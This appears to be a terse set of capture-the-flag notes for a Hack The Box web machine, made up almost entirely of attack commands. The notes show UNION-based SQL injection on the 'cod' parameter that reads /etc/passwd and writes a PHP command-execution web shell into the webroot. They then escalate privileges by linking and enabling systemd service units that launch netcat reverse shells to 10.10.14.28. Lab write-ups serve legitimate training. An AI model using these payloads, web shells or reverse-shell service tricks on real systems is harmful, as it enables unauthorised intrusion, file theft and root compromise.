sql injection on GET cod=

```
http://supersecurehotel.htb/room.php?cod=1%20order%20by%207
1 order by 7

http://supersecurehotel.htb/room.php?cod=0%20union%20select%201,version(),user(),4,5,6,7

http://supersecurehotel.htb/room.php?cod=0%20union%20select%201,2,3,load_file(%27/etc/passwd%27),5,6,7

cod=0 union select 1,2,3,load_file('/etc/passwd'),5,6,7

try writing fiile

try to visit this and understand what is the path of webroot
/etc/apache2/sites-enabled/000-default.conf.

http://supersecurehotel.htb/room.php?cod=-1 union select 1,'<?php system($_REQUEST["exec"]); ?>',3,4,5,6,7 into outfile '/var/www/html/umbu.php'-- -
```

echo '[Service]
Type=oneshot
ExecStart=/bin/sh /tmp/kama.sh
[Install]
WantedBy=multi-user.target' > /home/pepper/lol.service
systemctl link /home/pepper/lol.service
systemctl enable --now /home/pepper/lol.service

echo 'nc 10.10.14.28 4141 -e /bin/sh' > /tmp/shell2.sh


```
mkdir -p ~/.config/systemd/user
cd ~/.config/systemd/user

echo '[Unit]
Description=root shell

[Service]
Type=oneshot
ExecStart=/bin/sh -c "nc 10.10.14.28 7777 -e /bin/bash"

[Install]
WantedBy=multi-user.target' > test.service

/bin/systemctl link /home/pepper/.config/systemd/user/test.service
/bin/systemctl daemon-reload
/bin/systemctl start test.service
```